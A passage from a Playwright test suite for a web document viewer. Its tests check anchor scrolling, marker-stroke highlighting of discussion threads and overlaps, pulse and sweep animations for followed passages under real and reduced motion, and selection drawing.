    f.evaluate((backward) => {
      const last = [...document.querySelectorAll('#doc > p')].at(-1)!.firstChild!;
      const note = document.querySelector('.footnotes li em')!.firstChild!;
      if (backward) document.getSelection()!.setBaseAndExtent(note, 2, last, 5);
      else document.getSelection()!.setBaseAndExtent(last, 5, note, 2);
    }, backward);
  const quote = async () => (await reported(page)).selections.at(-1)?.quote;
  await drag(false);
  await expect.poll(quote).toBe('paragraph.');
  await drag(true);
  await expect.poll(quote).toBe('The *no');
});

test('an anchor scrolls the page to bring what it names to the top: a heading, not one Show changes shows removed, its line in the source view, an id or a name the doc gave; one naming nothing does nothing', async ({
  page,
}) => {
  await loadBundle(page, code);
  const filler = Array.from({ length: 30 }, (_, i) => `Paragraph ${i + 1}: ${'words that fill a few lines of the doc '.repeat(4)}`).join('\n\n');
  const source = `# Top\n\n${filler}\n\n## The details\n\n${filler}\n\n<p id="raw-id">Raw id.</p>\n\n${filler}\n\n<a name="raw-name">Raw name.</a>\n\n${filler}\n`;
  await show(page, source);
  const f = await frame(page);
  // How far from the window's top it's drawn.
  const fromTop = async (target: Locator) =>
    Math.abs((await page.locator('iframe.doc-frame').evaluate((e) => e.getBoundingClientRect().top)) + (await target.evaluate((e) => e.getBoundingClientRect().top)));
  const anchor = (fragment: string) => page.evaluate((fragment) => window.docFrame.anchor(fragment), fragment);
  const anchors = async () => (await reported(page)).anchors;

  await anchor('the-details');
  await expect.poll(() => fromTop(f.getByRole('heading', { name: 'The details' }))).toBeLessThanOrEqual(1);
  await anchor('raw-id');
  await expect.poll(() => fromTop(f.getByText('Raw id.'))).toBeLessThanOrEqual(1);
  // Answered in order: the one after it scrolling, it didn't.
  await anchor('missing');
  await anchor('raw-name');
  await expect.poll(() => fromTop(f.getByText('Raw name.'))).toBeLessThanOrEqual(1);
  expect(await anchors()).toEqual(['the-details', 'raw-id', 'raw-name']);

  // Show changes draws a heading the agent removed with the same id, before the one still there.
  const top = source.indexOf('Paragraph 1:');
  await show(page, source, [], [{ id: 'change-0', start: top, end: top, removed: '## The details\n\nOld details.\n\n' }]);
  await expect(f.getByRole('heading', { name: 'The details' })).toHaveCount(2);
  await page.evaluate(() => window.scrollTo(0, 0));
  await anchor('the-details');
  await expect.poll(() => fromTop(f.getByRole('heading', { name: 'The details' }).last())).toBeLessThanOrEqual(1);

  await sourceView(page);
  await page.evaluate(() => window.scrollTo(0, 0));
  await anchor('the-details');
  await expect.poll(() => fromTop(f.locator('.source-line', { hasText: '## The details' }))).toBeLessThanOrEqual(1);
});

test('the placeholder doc goes once the frame drew the doc, the doc’s place already its height', async ({ page }) => {
  await loadBundle(page, code);
  await page.evaluate(() => {
    const w = window as unknown as { sent: { kind: string; height?: number }[]; slotWhenDrawn?: number };
    w.sent = [];
    window.addEventListener('message', (e) => {
      if (e.source === document.querySelector('iframe')?.contentWindow) w.sent.push({ kind: e.data.kind, height: e.data.height });
    });
    const observer = new MutationObserver(() => {
      if (!document.querySelector('.doc-frame-slot') || document.querySelector('.placeholder-doc')) return;
      w.slotWhenDrawn = document.querySelector('.doc-frame-slot')!.getBoundingClientRect().height;
      observer.disconnect();
    });
    observer.observe(document.body, { childList: true, subtree: true });
  });
  await show(page, `# Doc\n\n${'Filler text. '.repeat(200)}\n`);
  await expect(page.locator('.placeholder-doc')).toHaveCount(0);

  const { sent, slotWhenDrawn } = await page.evaluate(() => {
    const w = window as unknown as { sent: { kind: string; height?: number }[]; slotWhenDrawn: number };
    return { sent: w.sent, slotWhenDrawn: w.slotWhenDrawn };
  });
  const drawnAt = sent.findIndex((m) => m.kind === 'positions');
  const docHeight = sent.slice(0, drawnAt).findLast((m) => m.kind === 'height')!.height!;
  expect(docHeight).toBeGreaterThan(200);
  expect(slotWhenDrawn).toBe(docHeight);
});

// Opacities of each pass, by thread kind.
const PASSES = {
  light: { blend: 'multiply', thread: [0.8, 0.5], open: [0.85, 0.75, 0.6] },
  dark: { blend: 'lighten', thread: [0.55, 0.4], open: [0.6, 0.45, 0.35] },
};

for (const colorScheme of ['light', 'dark'] as const) {
  test(`thread passages are marked line by line with marker strokes, which follow the text, ${colorScheme}`, async ({ page }) => {
    await page.emulateMedia({ colorScheme });
    await loadBundle(page, code);
    const long = 'A passage long enough to wrap over several lines of the doc, whatever the screen. '.repeat(4).trim();
    const source = `${long}\n\n| Name | Value |\n|---|---|\n| alpha | a cell passage |\n`;
    const cell = source.indexOf('a cell passage');
    await show(page, source, [
      { id: 't1', seed: '1', kind: 'thread', start: 0, end: long.length },
      { id: 't2', seed: '2', kind: 'open', start: cell, end: cell + 14 },
    ]);
    const f = await frame(page);

    // Each line of a passage's text, from the text node holding it, and each stroke drawn.
    const drawn = () =>
      f.evaluate(
        ([long, cell]) => {
          const lines = (text: string) => {
            const walker = document.createTreeWalker(document.getElementById('doc')!, NodeFilter.SHOW_TEXT);
            for (let n = walker.nextNode(); n; n = walker.nextNode()) {
              const i = n.textContent!.indexOf(text);
              if (i < 0) continue;
              const r = document.createRange();
              r.setStart(n, i);
              r.setEnd(n, i + text.length);
              return Array.from(r.getClientRects(), ({ left, top, width, height }) => ({ left, top, width, height }));
            }
            throw new Error(`no ${text} in the doc`);
          };
          const colour = (token: string) => {
            const probe = document.body.appendChild(document.createElement('i'));
            probe.style.color = `var(${token})`;
            const c = getComputedStyle(probe).color;
            probe.remove();
            return c;
          };
          const layer = document.querySelector('.strokes')!.getBoundingClientRect();
          const strokes = Array.from(document.querySelectorAll<SVGSVGElement>('.strokes svg.marker'), (s) => {
            const drawn = s.getBoundingClientRect();
            return {
              kind: s.classList.contains('open') ? 'open' : 'thread',
              // The box the stroke is stretched over, and what's drawn in it.
              box: { left: layer.left + s.x.baseVal.value, top: layer.top + s.y.baseVal.value, width: s.width.baseVal.value, height: s.height.baseVal.value },
              drawn: { left: drawn.left, top: drawn.top, right: drawn.right, bottom: drawn.bottom },
              passes: Array.from(s.querySelectorAll('path'), (p) => {
                const style = getComputedStyle(p);
                return { fill: style.fill, opacity: Number(style.opacity), blend: style.mixBlendMode };
              }),
            };
          });
          return {
            lines: { thread: lines(long), open: lines(cell) },
            strokes,
            layer: { blend: getComputedStyle(document.querySelector('.strokes')!).mixBlendMode, pointer: getComputedStyle(document.querySelector('.strokes')!).pointerEvents },
            colours: { marker: colour('--marker'), deep: colour('--marker-deep') },
          };
        },
        [long, 'a cell passage'],
      );
    const check = async () => {
      const d = await drawn();
      expect(d.lines.thread.length).toBeGreaterThan(1);
      expect(d.lines.open).toHaveLength(1);
      expect(d.layer).toEqual({ blend: PASSES[colorScheme].blend, pointer: 'none' });
      for (const kind of ['thread', 'open'] as const) {
        const strokes = d.strokes.filter((s) => s.kind === kind);
        expect(strokes).toHaveLength(d.lines[kind].length);
        strokes.forEach((s, i) => {
          const line = d.lines[kind][i];
          expect(s.box.left).toBeCloseTo(line.left - 4, 0);
          expect(s.box.top).toBeCloseTo(line.top - 2, 0);
          expect(s.box.width).toBeCloseTo(line.width + 8, 0);
          expect(s.box.height).toBeCloseTo(line.height + 4, 0);
          expect(s.drawn.left).toBeGreaterThanOrEqual(s.box.left - 0.5);
          expect(s.drawn.top).toBeGreaterThanOrEqual(s.box.top - 0.5);
          expect(s.drawn.right).toBeLessThanOrEqual(s.box.left + s.box.width + 0.5);
          expect(s.drawn.bottom).toBeLessThanOrEqual(s.box.top + s.box.height + 0.5);
          expect(s.passes).toEqual(
            PASSES[colorScheme][kind].map((opacity, p) => ({
              fill: p === 0 ? d.colours.marker : d.colours.deep,
              opacity: expect.closeTo(opacity, 5),
              blend: PASSES[colorScheme].blend,
            })),
          );
        });
      }
      return d.lines.thread.length;
    };
    let before = 0;
    await expect(async () => {
      before = await check();
    }).toPass();

    // Narrower, the passage wraps on more lines, and the strokes follow.
    const viewport = page.viewportSize()!;
    await page.setViewportSize({ width: Math.round(viewport.width * 0.6), height: viewport.height });
    await expect(async () => expect(await check()).toBeGreaterThan(before)).toPass();

    // A font that loads late can move the text without changing the doc's size: the strokes follow it.
    const left = (await drawn()).lines.thread[0].left;
    await f.evaluate(() => {
      const p = document.querySelector<HTMLElement>('#doc p')!;
      p.style.position = 'relative';
      p.style.left = '12px';
      document.fonts.dispatchEvent(new Event('loadingdone'));
    });
    expect((await drawn()).lines.thread[0].left).toBeCloseTo(left + 12, 0);
    await expect(async () => {
      await check();
    }).toPass();
  });
}

for (const colorScheme of ['light', 'dark'] as const) {
  for (const view of ['rendered', 'source'] as const) {
    test(`text under several thread highlights is told apart from text under one, by its tint and a bracket under it, ${view}, ${colorScheme}`, async ({ page }) => {
      await page.emulateMedia({ colorScheme });
      await loadBundle(page, code);
      const source = 'The quick fox grabs the handle firmly and runs away.\n';
      const at = (s: string) => ({ start: source.indexOf(s), end: source.indexOf(s) + s.length });
      const sentence = { id: 't1', seed: '1', kind: 'thread', start: 0, end: source.trimEnd().length } as const;
      const middle = { id: 't2', seed: '2', kind: 'thread', ...at('grabs the handle firmly') } as const;
      const inner = { id: 't3', seed: '3', kind: 'thread', ...at('handle') } as const;
      const wideText = 'quick fox grabs the handle firmly';
      const wide = { id: 't4', seed: '4', kind: 'thread', ...at(wideText) } as const;
      const f = await (async () => {
        await show(page, source, [sentence], [], view);
        return frame(page);
      })();
      // Not shown again, which draws the source view again after painting the highlights.
      const highlight = (...hs: Parameters<Window['docFrame']['highlight']>[0]) => page.evaluate((hs) => window.docFrame.highlight(hs), hs);

      const overlaps = () =>
        f.evaluate((wideText) => {
          const colour = (token: string) => {
            const probe = document.body.appendChild(document.createElement('i'));
            probe.style.color = `var(${token})`;
            const c = getComputedStyle(probe).color;
            probe.remove();
            return c;
          };
          const rect = (text: string) => {
            const walker = document.createTreeWalker(document.getElementById('doc')!, NodeFilter.SHOW_TEXT);
            for (let n = walker.nextNode(); n; n = walker.nextNode()) {
              const i = n.textContent!.indexOf(text);
              if (i < 0) continue;
              const r = document.createRange();
              r.setStart(n, i);
              r.setEnd(n, i + text.length);
              const { left, right } = r.getBoundingClientRect();
              return { left, right };
            }
            throw new Error(`no ${text} in the doc`);
          };
          const strokes = Array.from(document.querySelectorAll<SVGSVGElement>('.strokes svg.marker.overlap'), (s) => {
            const elements = Array.from(s.querySelectorAll('path'));
            const paths = elements.map((p) => getComputedStyle(p));
            const bracket = paths[paths.length - 1];
            // Where the bracket's ticks are drawn: its path's ends, not the box it's drawn in.
            const { left, right } = elements[elements.length - 1].getBoundingClientRect();
            return {
              depth: s.getAttribute('class')!.match(/depth-(\d)/)![1],
              left,
              right,
              tints: paths.slice(0, -1).map((p) => ({ fill: p.fill, opacity: Number(p.opacity), blend: p.mixBlendMode })),
              bracket: { stroke: bracket.stroke, width: bracket.strokeWidth, fill: bracket.fill },
            };
          });
          return {
            strokes,
            rects: { handle: rect('handle'), before: rect('grabs the '), after: rect(' firmly'), wide: rect(wideText) },
            colours: { ink: colour('--ink'), deep: colour('--marker-deep') },
            threads: document.querySelectorAll('.strokes svg.marker.thread').length,
          };
        }, wideText);

      // One highlight over a stretch has no bracket and no extra tint.
      await expect.poll(async () => (await overlaps()).threads).toBeGreaterThan(0);
      expect((await overlaps()).strokes).toEqual([]);

      const tint = colorScheme === 'light' ? 0.5 : 0.4;
      const blend = colorScheme === 'light' ? 'multiply' : 'lighten';
      const stroke = (d: Awaited<ReturnType<typeof overlaps>>, depth: number, tints: number, width: string) => {
        const [found] = d.strokes.filter((s) => s.depth === String(depth));
        expect(found).toBeDefined();
        expect(found.tints).toEqual(Array.from({ length: tints }, () => ({ fill: d.colours.deep, opacity: tint, blend })));
        expect(found.bracket).toEqual({ stroke: d.colours.ink, width, fill: 'none' });
        return found;
      };

      // A second highlight inside the first: the bracket spans the inner passage, edge to edge.
      await highlight(sentence, inner);
      await expect.poll(async () => (await overlaps()).strokes.length).toBe(1);
      let d = await overlaps();
      const two = stroke(d, 2, 1, '2px');
      expect(two.left).toBeCloseTo(d.rects.handle.left, 0);
      expect(two.right).toBeCloseTo(d.rects.handle.right, 0);

      // A third, around the inner one: the stretches the second adds are two deep, the inner one three.
      await highlight(sentence, middle, inner);
      await expect.poll(async () => (await overlaps()).strokes.length).toBe(3);
      d = await overlaps();
      const three = stroke(d, 3, 2, '3px');
      expect(three.left).toBeCloseTo(d.rects.handle.left, 0);
      expect(three.right).toBeCloseTo(d.rects.handle.right, 0);
      expect(d.strokes.filter((s) => s.depth === '2')).toHaveLength(2);
      stroke(d, 2, 1, '2px');
      expect(d.strokes.find((s) => s.depth === '2')!.left).toBeCloseTo(d.rects.before.left, 0);

      // A wide inner passage on one line: the box the bracket is drawn in is stretched further, and its ticks
      // still fall on the passage's ends.
      await highlight(sentence, wide);
      await expect.poll(async () => (await overlaps()).strokes.length).toBe(1);
      d = await overlaps();
      expect(d.rects.wide.right - d.rects.wide.left).toBeGreaterThan(200);
      const wideStroke = stroke(d, 2, 1, '2px');
      expect(wideStroke.left).toBeCloseTo(d.rects.wide.left, 0);
      expect(wideStroke.right).toBeCloseTo(d.rects.wide.right, 0);

      // Resolved threads aren't drawn, so they don't make an overlap.
      await highlight(sentence, { ...inner, kind: 'resolved' });
      await expect.poll(async () => (await overlaps()).strokes.length).toBe(0);
    });
  }
}

test('the open thread is outlined in ink, a draft not, and its strokes pulse once when asked, without reduced motion', async ({ page }) => {
  await loadBundle(page, code);
  const source = 'One passage here.\n\nThe open passage there.\n\nA draft passage.\n';
  const at = (s: string) => ({ start: source.indexOf(s), end: source.indexOf(s) + s.length });
  const highlights = [
    { id: 't1', seed: '1', kind: 'thread', ...at('One passage') },
    { id: 't2', seed: '2', kind: 'open', ...at('The open passage') },
    { id: 'draft', seed: 'draft', kind: 'draft', ...at('A draft passage') },
  ] as const;
  await show(page, source, [...highlights]);
  const f = await frame(page);
  // From here the clock moves only as the test plays it on.
  await page.clock.install();
  await page.clock.pauseAt(Date.now() + 1000);
  // Each stroke's thread and first pass: its outline, and its pulse.
  const strokes = () =>
    f.evaluate(() => {
      const probe = document.body.appendChild(document.createElement('i'));
      probe.style.color = 'var(--ink)';
      const ink = getComputedStyle(probe).color;
      probe.remove();
      return Array.from(document.querySelectorAll('.strokes svg.marker'), (s) => {
        const style = getComputedStyle(s.querySelector('path')!);
        const kind = ['open', 'draft'].find((k) => s.classList.contains(k)) ?? 'thread';
        return `${kind}: ${style.stroke === ink ? 'ink' : style.stroke}, ${style.animationName} ${style.animationDelay}`;
      });
    });
  // Draws the strokes again, as a layout change does.
  const redraw = () => page.evaluate((h) => window.docFrame.show(h.source, [...h.highlights]), { source, highlights });
  const [thread, draft] = ['thread: none, none 0s', 'draft: none, none 0s'];
  await expect.poll(strokes).toEqual([thread, 'open: ink, none 0s', draft]);
  expect(await f.evaluate(() => getComputedStyle(document.querySelector('.marker.open path')!).strokeWidth)).toBe('1.5px');

  await page.evaluate(() => window.docFrame.pulse('t2'));
  await expect.poll(strokes).toEqual([thread, 'open: ink, shit-pulse 0s', draft]);
  // Drawn again mid-pulse, the strokes go on with it.
  await page.clock.runFor(300);
  await redraw();
  await expect.poll(strokes).toEqual([thread, 'open: ink, shit-pulse -0.3s', draft]);
  // Once it's over, they don't pulse again.
  await page.clock.runFor(600);
  await redraw();
  await expect.poll(strokes).toEqual([thread, 'open: ink, none 0s', draft]);

  await page.emulateMedia({ reducedMotion: 'reduce' });
  await page.evaluate(() => window.docFrame.pulse('t2'));
  await expect.poll(() => f.evaluate(() => document.querySelectorAll('.strokes svg.marker.pulse').length)).toBe(1);
  expect(await strokes()).toEqual([thread, 'open: ink, none 0s', draft]);
});

test('a block passage asked to pulse pulses its outline, again on each ask, without reduced motion', async ({ page }) => {
  await loadBundle(page, code);
  const source = 'Before.\n\n```mermaid\ngraph TD; A-->B\n```\n';
  const diagram = source.indexOf('```mermaid');
  await show(page, source, [{ id: 't1', seed: '1', kind: 'open', start: diagram, end: diagram + 10 }]);
  await firstDrawn(page);
  const f = await frame(page);
  await expect.poll(() => f.evaluate(() => document.querySelector('.mermaid-diagram')!.getAttribute('data-highlight'))).toBe('open');
  const running = () => f.evaluate(() => document.querySelector('.mermaid-diagram')!.getAnimations().map((a) => `${(a as CSSAnimation).animationName} ${a.playState}`));
  expect(await running()).toEqual([]);

  await page.evaluate(() => window.docFrame.pulse('t1'));
  await expect.poll(running).toEqual(['shit-pulse-outline running']);
  // Once over, the next ask pulses it again.
  await f.evaluate(() => document.querySelector('.mermaid-diagram')!.getAnimations().forEach((a) => a.finish()));
  expect(await running()).toEqual([]);
  await page.evaluate(() => window.docFrame.pulse('t1'));
  await expect.poll(running).toEqual(['shit-pulse-outline running']);

  await page.emulateMedia({ reducedMotion: 'reduce' });
  expect(await running()).toEqual([]);
});

// What shows of a followed passage: the fractions of each line its strokes show between, from the clip over them, the
// width of the border over each and that of the one around each block lit whole.
const lit = (f: Frame) =>
  f.evaluate(() => ({
    lines: [...document.querySelectorAll('.marker.followed')].map((s) => {
      const clip = document.querySelector(s.closest('g')!.getAttribute('clip-path')!.slice(4, -1))!.firstElementChild!;
      const [box, shown] = [s, clip].map((e) => ({ x: Number(e.getAttribute('x')), width: Number(e.getAttribute('width')) }));
      return [shown.x - box.x, shown.x + shown.width - box.x].map((x) => Math.round((x / box.width) * 1000) / 1000);
    }),
    borders: [...document.querySelectorAll('.followed-border path')].map((p) => parseFloat(getComputedStyle(p).strokeWidth)),
    blocks: [...document.querySelectorAll('[data-followed]')].map((b) => parseFloat(getComputedStyle(b).boxShadow.match(/0px 0px 0px ([\d.]+px)/)![1])),
  }));
type Lit = Awaited<ReturnType<typeof lit>>;

// Lights up the linked passage id, on a clock that only the test moves, up to its first frame.
async function light(page: Page, f: Frame, id: string) {
  await f.evaluate(() => document.querySelectorAll('.marker.followed').forEach((s) => s.setAttribute('data-before', '')));
  await page.evaluate((i) => window.docFrame.pulse(i), id);
  await expect(page.frameLocator('iframe.doc-frame').locator('.marker.followed:not([data-before])').first()).toBeAttached();
  await expect(page.frameLocator('iframe.doc-frame').locator('.marker.followed[data-before]')).toHaveCount(0);
  await page.clock.runFor(FRAME_MS);
}
const FRAME_MS = 16;

test('a followed passage is drawn left to right line after line, swells its border and takes it back, stops and is erased the same way, in the time its length takes', async ({ page }) => {
  await loadBundle(page, code);
  const texts = { short: 'Redis', half: 'about half of a line here', line: 'Stretched over all of the line.', long: `It goes on ${'and on '.repeat(80)}to its end.` };
  const source = `We keep it in ${texts.short} now.\n\nThis is ${texts.half} or so.\n\n${texts.line}\n\n${texts.long}\n`;
  const ids = Object.keys(texts) as (keyof typeof texts)[];
  await show(
    page,
    source,
    ids.map((id) => ({ id, seed: '', kind: 'passage', start: source.indexOf(texts[id]), end: source.indexOf(texts[id]) + texts[id].length })),
  );
  const f = await frame(page);
  // Nothing of a linked passage is drawn at rest.
  expect((await lit(f)).lines).toEqual([]);
  await f.evaluate(() => (document.querySelectorAll<HTMLElement>('#doc p')[2].style.textAlignLast = 'justify'));
  await page.clock.install();
  await page.clock.pauseAt(Date.now() + 1000);

  for (const id of ids) {
    // The text's length, of lines of the column.
    const { length, count } = await f.evaluate((text) => {
      const node = [...document.querySelectorAll('#doc p')].map((p) => p.firstChild as Text).find((t) => t.data.includes(text))!;
      const range = document.createRange();
      range.setStart(node, node.data.indexOf(text));
      range.setEnd(node, node.data.indexOf(text) + text.length);
      const rects = [...range.getClientRects()];
      return { length: rects.reduce((sum, r) => sum + r.width, 0) / document.getElementById('doc')!.getBoundingClientRect().width, count: rects.length };
    }, texts[id]);
    if (id === 'line') expect([Math.round(length * 100), count]).toEqual([100, 1]);
    if (id === 'long') expect(count).toBeGreaterThan(2);
    const sweep = Math.min(1000, Math.max(400, length * 1000));

    await light(page, f, id);
    const STEP = 50;
    const seen: ({ ms: number } & Lit)[] = [];
    for (let ms = 0; ; ms += STEP) {
      const now = await lit(f);
      if (now.lines.length === 0 || ms > 5000) {
        seen.push({ ms, ...now });
        break;
      }
      seen.push({ ms, ...now });
      await page.clock.runFor(STEP);
    }
    expect(seen[0].lines).toEqual(Array(count).fill([0, 0]));
    const playing = seen.slice(0, -1);
    const first = (what: (s: Lit) => boolean, from = 0) => playing.find((s) => s.ms >= from && what(s))!.ms;
    const drawn = first((s) => s.lines.every(([from, to]) => from === 0 && to === 1));
    const peak = playing.reduce((a, b) => (b.borders[0] > a.borders[0] ? b : a));
    const bare = first((s) => s.borders.every((b) => b === 0), peak.ms);
    const erasing = first((s) => s.lines[0][0] > 0);
    const over = seen.at(-1)!.ms;
    expect(peak.borders).toEqual(Array(count).fill(expect.closeTo(4, 1)));
    // As close as the steps the test takes and a frame tell.
    for (const [at, expected] of [
      [drawn, sweep],
      [peak.ms, sweep + 700],
      [bare, sweep + 1400],
      [erasing, sweep + 1600],
      [over, 2 * sweep + 1600],
    ]) {
      expect(Math.abs(at - expected), `${id}: ${at} for ${expected}`).toBeLessThanOrEqual(STEP + FRAME_MS);
    }
    for (const { lines, borders } of playing) {
      const whole = lines.every(([from, to]) => from === 0 && to === 1);
      if (borders.some((b) => b > 0)) expect(whole).toBe(true);
      // A line starts once the one before it ended, drawn and erased.
      lines.slice(1).forEach(([from, to], i) => {
        if (to > 0) expect(lines[i][1]).toBe(1);
        if (from > 0) expect(lines[i][0]).toBe(1);
      });
    }
  }
});

test('a passage followed while another lights up takes its place, the same one starts over, and strokes drawn again go on', async ({ page }) => {
  await loadBundle(page, code);
  const source = 'We keep it in Redis now.\n\nIt expires after an hour.\n';
  const passage = (id: string, text: string) => ({ id, seed: '', kind: 'passage' as const, start: source.indexOf(text), end: source.indexOf(text) + text.length });
  const both = [passage('p1', 'Redis'), passage('p2', 'an hour')];
  await show(page, source, both);
  const f = await frame(page);
  await page.clock.install();
  await page.clock.pauseAt(Date.now() + 1000);
  const stroke = page.frameLocator('iframe.doc-frame').locator('.marker.followed');
  const over = (text: string) =>
    f.evaluate((t) => {
      const s = document.querySelector('.marker.followed')!.getBoundingClientRect();
      const p = [...document.querySelectorAll('#doc p')].find((p) => p.textContent.includes(t))!.getBoundingClientRect();
      return s.top < p.bottom && s.bottom > p.top;
    }, text);

  await light(page, f, 'p1');
  await page.clock.runFor(200);
  expect(await over('Redis')).toBe(true);
  expect((await lit(f)).lines[0][1]).toBeCloseTo(0.5, 1);
  await light(page, f, 'p2');
  await expect(stroke).toHaveCount(1);
  expect(await over('an hour')).toBe(true);
  expect((await lit(f)).lines).toEqual([[0, 0]]);
  await page.clock.runFor(200);
  await light(page, f, 'p2');
  expect((await lit(f)).lines).toEqual([[0, 0]]);

  // Drawn again, as for a new version, they go on from where they were.
  await page.clock.runFor(200);
  const before = (await lit(f)).lines[0][1];
  expect(before).toBeGreaterThan(0.3);
  // Drawn between two frames, they are where the next one would have them.
  const goesOn = async () => expect(Math.abs((await lit(f)).lines[0][1] - before)).toBeLessThanOrEqual(FRAME_MS / 400);
  await stroke.evaluate((s) => s.setAttribute('data-before', ''));
  const newer = `${source}\nMore.\n`;
  await page.evaluate((s) => window.docFrame.version(s), newer);
  await expect(page.frameLocator('iframe.doc-frame').getByText('More.')).toBeAttached();
  await expect(stroke.and(page.frameLocator('iframe.doc-frame').locator(':not([data-before])'))).toHaveCount(1);
  await goesOn();
  // The version may come before where its passages are.
  await page.evaluate(() => window.docFrame.highlight([]));
  await expect(stroke).toHaveCount(0);
  await page.evaluate((hs) => window.docFrame.highlight(hs), both);
  await expect(stroke).toHaveCount(1);
  await goesOn();

  // Asked for anew, it is dropped before the page scrolls back to it.
  await page.evaluate(([s, hs]) => window.docFrame.show(s, hs, [], 'rendered', 'p2'), [newer, both] as const);
  await expect(stroke).toHaveCount(0);

  // It starts at its first frame, which a tab in the background has only once it's shown.
  await page.evaluate(() => window.docFrame.pulse('p1'));
  await expect(stroke).toHaveCount(1);
  await page.clock.fastForward(10_000);
  await expect(stroke).toHaveCount(1);
  expect((await lit(f)).lines).toEqual([[0, 0]]);
});

test('a followed passage goes on from where it was as the window is resized midway', async ({ page }) => {
  await loadBundle(page, code);
  const source = `${'wide '.repeat(200)}\n`;
  await show(page, source);
  const f = await frame(page);
  // Words for 0.6 of a line, so still one in a window a fifth narrower.
  const words = await f.evaluate(() => {
    const range = document.createRange();
    range.setStart(document.querySelector('#doc p')!.firstChild!, 0);
    range.setEnd(document.querySelector('#doc p')!.firstChild!, 5);
    return Math.round((0.6 * document.getElementById('doc')!.getBoundingClientRect().width) / range.getBoundingClientRect().width);
  });
  await page.evaluate((end) => window.docFrame.highlight([{ id: 'p1', seed: '', kind: 'passage', start: 0, end }]), words * 5 - 1);
  await page.clock.install();
  await page.clock.pauseAt(Date.now() + 1000);
  await light(page, f, 'p1');
  await page.clock.runFor(300);
  const before = (await lit(f)).lines;
  expect(before).toEqual([[0, expect.closeTo(0.5, 1)]]);

  const doc = page.frameLocator('iframe.doc-frame');
  await doc.locator('.marker.followed').evaluate((s) => s.setAttribute('data-before', ''));
  const { width, height } = page.viewportSize()!;
  await page.setViewportSize({ width: Math.round(width * 0.8), height });
  await expect(doc.locator('.marker.followed:not([data-before])')).toHaveCount(1);
  const after = (await lit(f)).lines;
  expect(after).toHaveLength(1);
  expect(Math.abs(after[0][1] - before[0][1])).toBeLessThanOrEqual(FRAME_MS / 500);
});

test('a followed passage in a block that scrolls is drawn over what shows of it and stays clipped to it, and a diagram and an image swell their outline alone', async ({ page }) => {
  await loadBundle(page, code);
  const source = `\`\`\`\n${'wide '.repeat(100)}\n\`\`\`\n\n\`\`\`mermaid\ngraph TD; A-->B\n\`\`\`\n\nSee ![the cat](cat.png) there.\n`;
  const passage = (id: string, text: string) => ({ id, seed: '', kind: 'passage' as const, start: source.indexOf(text), end: source.indexOf(text) + text.length });
  await show(page, source, [passage('code', 'wide '.repeat(99).trim()), passage('diagram', 'graph TD; A-->B'), passage('image', '![the cat](cat.png)')]);
  await firstDrawn(page);
  const f = await frame(page);
  await page.clock.install();
  await page.clock.pauseAt(Date.now() + 1000);

  await light(page, f, 'code');
  await page.clock.runFor(400);
  // As far as over text that shows whole: a second for a line of the column.
  const drawn = await f.evaluate(() => {
    const clip = document.querySelector(document.querySelector('.marker.followed')!.closest('g')!.getAttribute('clip-path')!.slice(4, -1))!.firstElementChild!;
    return Number(clip.getAttribute('width')) / document.getElementById('doc')!.getBoundingClientRect().width;
  });
  expect(Math.abs(drawn - 0.4)).toBeLessThan(0.05);
  await page.clock.runFor(800);
  const clipped = await f.evaluate(() => {
    const block = document.querySelector('pre')!.getBoundingClientRect();
    const left = document.querySelector('.strokes')!.getBoundingClientRect().left;
    return ['.marker.followed', '.followed-border'].map((s) => {
      const clips: Element[] = [];
      for (let g = document.querySelector(s)!.closest('g[clip-path]'); g; g = g.parentElement!.closest('g[clip-path]')) clips.push(document.querySelector(g.getAttribute('clip-path')!.slice(4, -1))!.firstElementChild!);
      const box = clips.at(-1)!;
      return { clips: clips.length, inside: left + Number(box.getAttribute('x')) + Number(box.getAttribute('width')) <= block.right + 1 };
    });
  });
  expect(clipped).toEqual([
    { clips: 2, inside: true },
    { clips: 1, inside: true },
  ]);

  for (const id of ['diagram', 'image']) {
    await page.evaluate((i) => window.docFrame.pulse(i), id);
    await expect(page.frameLocator('iframe.doc-frame').locator('.marker.followed')).toHaveCount(0);
    await page.clock.runFor(FRAME_MS + 700);
    expect(await lit(f)).toEqual({ lines: [], borders: [], blocks: [expect.closeTo(4, 1)] });
    // Nothing around it cuts the border off.
    expect(
      await f.evaluate(() => {
        const clips: string[] = [];
        for (let e = document.querySelector('[data-followed]')!.parentElement; e && e.id !== 'doc'; e = e.parentElement) if (getComputedStyle(e).overflow !== 'visible') clips.push(e.className);
        return clips;
      }),
    ).toEqual([]);
    await page.clock.runFor(350);
    expect((await lit(f)).blocks).toEqual([expect.closeTo(3, 0)]);
    await page.clock.runFor(400);
    expect((await lit(f)).blocks).toEqual([]);
  }
});

test('with reduced motion a followed passage shows whole with a still border for 2 s, then goes', async ({ page }) => {
  await page.emulateMedia({ reducedMotion: 'reduce' });
  await loadBundle(page, code);
  const source = 'We keep it in Redis now.\n';
  await show(page, source, [{ id: 'p1', seed: '', kind: 'passage', start: source.indexOf('Redis'), end: source.indexOf(' now') }]);
  const f = await frame(page);
  await page.clock.install();
  await page.clock.pauseAt(Date.now() + 1000);
  await light(page, f, 'p1');
  const still = { lines: [[0, 1]], borders: [1.5], blocks: [] };
  expect(await lit(f)).toEqual(still);
  expect(await f.evaluate(() => getComputedStyle(document.querySelector('.followed-border')!).filter)).toBe('none');
  await page.clock.runFor(1000);
  expect(await lit(f)).toEqual(still);
  await page.clock.runFor(950);
  expect(await lit(f)).toEqual(still);
  await page.clock.runFor(100);
  expect(await lit(f)).toEqual({ lines: [], borders: [], blocks: [] });
});

// The selection's strokes: the box each is stretched over, its paths and how they're drawn.
function selectionStrokes(f: Frame) {
  return f.evaluate(() => {
    const layer = document.querySelector('.strokes')!.getBoundingClientRect();
    return Array.from(document.querySelectorAll<SVGSVGElement>('.strokes > .selection svg.marker.selection'), (s) => ({
      box: { left: layer.left + s.x.baseVal.value, top: layer.top + s.y.baseVal.value, width: s.width.baseVal.value, height: s.height.baseVal.value },
      paths: Array.from(s.querySelectorAll('path'), (p) => p.getAttribute('d')!),
      passes: Array.from(s.querySelectorAll('path'), (p) => {
        const style = getComputedStyle(p);
        return { fill: style.fill, opacity: Number(style.opacity), blend: style.mixBlendMode };
      }),
      clipped: s.parentElement!.hasAttribute('clip-path'),
    }));
  });
}

for (const colorScheme of ['light', 'dark'] as const) {
  test(`a selection is drawn with marker strokes, a line each, as a thread's passage is, in both views, ${colorScheme}`, async ({ page }) => {
    await page.emulateMedia({ colorScheme });
    await loadBundle(page, code);
    const long = 'A passage long enough to wrap over several lines of the doc, whatever the screen. '.repeat(4).trim();
